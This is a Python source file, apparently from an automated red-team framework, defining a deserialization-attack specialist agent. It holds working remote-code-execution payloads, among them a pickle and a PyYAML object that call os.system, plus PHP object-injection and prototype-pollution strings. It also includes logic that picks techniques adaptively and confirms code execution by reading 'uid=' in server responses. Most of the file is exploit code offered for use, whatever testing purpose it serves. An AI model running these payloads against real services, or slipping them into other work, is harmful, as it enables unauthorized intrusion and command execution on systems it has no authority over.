"""ARES - Deserialization Specialist (Deser)
=============================================
This specialist exploits unsafe deserialization — when a server converts
serialized data back into objects without validating what's inside.

HOW DESERIALIZATION ATTACKS WORK:
  Many languages let you serialize objects into strings and deserialize
  them back. If the app deserializes user-controlled data, an attacker
  can craft a malicious serialized object that executes code when
  deserialized.

  PHP:    unserialize('O:11:"AdminAction":1:{s:3:"cmd";s:2:"id";}')
          -> Creates an AdminAction object with cmd="id"
          -> If __destruct() calls shell_exec($this->cmd), we get RCE

  Python: pickle.loads(b"cos\nsystem\n(S'id'\ntR.")
          -> pickle can instantiate any Python object
          -> We craft one that calls os.system('id')

  Java:   ObjectInputStream reads serialized data
          -> "Gadget chains" (Commons Collections, etc.) chain method
             calls to reach Runtime.exec()

LANGUAGE ECOSYSTEMS (14 techniques):
  PHP:    unserialize, phar:// wrapper, POP chains (Laravel, WordPress)
  Java:   ysoserial gadget chains (Commons Collections 1-7, Beanutils, etc.)
  Python: pickle, PyYAML unsafe_load, shelve, dill
  .NET:   BinaryFormatter, ObjectStateFormatter, ViewState
  Node:   prototype pollution, serialize-javascript
  Ruby:   Marshal.load

STATE SPACE (4 dimensions, ~80 states):
  1. language:    php/java/python/dotnet/node/ruby/unk
  2. deserializer: unserialize/ObjectInputStream/pickle/BinaryFormatter/unk
  3. gadget_found: yes/no (have we identified a usable gadget chain?)
  4. last_response: rce/partial/err/nul
"""

from __future__ import annotations
import base64

from agents.red_team.specialist_base import (
    SpecialistAgent, AttackContext, SpecialistResult, Payload
)
from engine.exploit_taxonomy import get_all_payloads


class DeserSpecialist(SpecialistAgent):
    SPECIALIST_ID = 'deser'
    SPECIALIST_NAME = 'Deserialization'
    ATTACK_CLASS = 'deserialization'

    AVAILABLE_ACTIONS = [
        'php_unserialize', 'phar_wrapper',
        'java_ysoserial', 'java_custom_gadget', 'java_spring',
        'python_pickle', 'python_yaml',
        'dotnet_binary_formatter',
        'node_prototype_pollution', 'node_constructor',
        'probe_deserializer', 'polyglot_payload',
        'type_confusion', 'property_oriented_chain',
    ]

    SEED_PAYLOADS = get_all_payloads('deser')[:20] or [
        'O:8:"stdClass":0:{}',
        'rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA==',
        "cos\nsystem\n(S'id'\ntR.",
        '{"__proto__":{"admin":true}}',
    ]

    TECHNIQUE_TO_PAYLOAD = {
        'php_unserialize': 'O:8:"stdClass":1:{s:4:"exec";s:2:"id";}',
        'phar_wrapper': 'phar://uploads/evil.phar/test',
        'java_ysoserial': '',  # Generated dynamically
        'java_custom_gadget': '',
        'python_pickle': "cos\nsystem\n(S'id'\ntR.",
        'dotnet_binary_formatter': '',
        'probe_deserializer': 'a:1:{i:0;s:4:"test";}',
        'polyglot_payload': '{"__class__":"os","__init__":{"cmd":"id"}}',
        'type_confusion': 'O:1:"S":1:{s:4:"type";i:1;}',
        'property_oriented_chain': '',
        # Extended from taxonomy
        'python_yaml': '!!python/object/apply:os.system ["id"]',
        'java_spring': '',  # Spring-specific gadget
        'node_prototype_pollution': '{"__proto__":{"admin":true}}',
        'node_constructor': '{"constructor":{"prototype":{"admin":true}}}',
    }

    def get_specialist_state_key(self, ctx: AttackContext) -> str:
        language = self.specialty_knowledge.get('language', 'unk')
        deser_type = self.specialty_knowledge.get('deserializer', 'unk')
        gadget = self.specialty_knowledge.get('gadget_found', 'no')
        resp = self._last_response_type()
        return f'l{language}_d{deser_type}_g{gadget}_r{resp}'

    def _last_response_type(self) -> str:
        if not self.attack_history:
            return 'unk'
        last = self.attack_history[-1]
        if last.fitness_score >= 0.9: return 'rce'
        if last.fitness_score >= 0.5: return 'partial'
        if last.fitness_score >= 0.2: return 'err'
        return 'nul'

    def select_technique(self, state_key: str) -> str:
        return self.select_action_type(self.AVAILABLE_ACTIONS, state_key=state_key)

    def build_payload(self, technique: str, ctx: AttackContext) -> Payload:
        base = self.TECHNIQUE_TO_PAYLOAD.get(technique, 'O:8:"stdClass":0:{}')

        lang = self.specialty_knowledge.get('language', '')

        # Build Python pickle RCE
        if technique == 'python_pickle':
            import pickle
            import os
            cmd = 'id'
            base = base64.b64encode(
                b"cos\nsystem\n(S'" + cmd.encode() + b"'\ntR."
            ).decode()

        # Adjust PHP POP chain with known classes
        if technique == 'property_oriented_chain' and lang == 'php':
            classes = self.specialty_knowledge.get('known_classes', [])
            if classes:
                cls = classes[0]
                base = f'O:{len(cls)}:"{cls}":1:{{s:4:"exec";s:2:"id";}}'

        evolved = self._get_evolved_variant(technique)
        if evolved and evolved.fitness > 0.7:
            base = evolved.raw

        param = ctx.params[0] if ctx.params else 'data'
        return Payload(
            type='deser', technique=technique, raw=base,
            target=ctx.target, param_name=param, delivery='body',
        )

    def interpret_response(self, response: dict) -> SpecialistResult:
        body = response.get('body', '')
        status = response.get('status', 0)
        result = SpecialistResult()

        # Full RCE
        if 'uid=' in body and 'gid=' in body:
            result.success = True
            result.fitness_score = 1.0
            result.reward = 10.0
            return result

        # Deserialization error with class info
        if 'unserialize' in body.lower() or '__wakeup' in body.lower():
            result.fitness_score = 0.6
            result.reward = 3.0
            result.learned_facts['language'] = 'php'
            result.learned_facts['deserializer'] = 'unserialize'
            # Extract class names from error
            import re
            classes = re.findall(r'class ["\'](\w+)["\']', body)
            if classes:
                result.learned_facts['known_classes'] = classes
            return result

        if 'ClassNotFoundException' in body or 'ObjectInputStream' in body:
            result.fitness_score = 0.5
            result.reward = 2.0
            result.learned_facts['language'] = 'java'
            result.learned_facts['deserializer'] = 'ObjectInputStream'
            return result

        if 'pickle' in body.lower() or 'unpickle' in body.lower():
            result.fitness_score = 0.5
            result.reward = 2.0
            result.learned_facts['language'] = 'python'
            result.learned_facts['deserializer'] = 'pickle'
            return result

        # Type error (close but wrong format)
        if status == 500 and any(w in body.lower() for w in ['type error', 'invalid', 'malformed']):
            result.fitness_score = 0.3
            result.reward = 0.5

        if result.fitness_score == 0:
            result.reward = -1.0

        return result
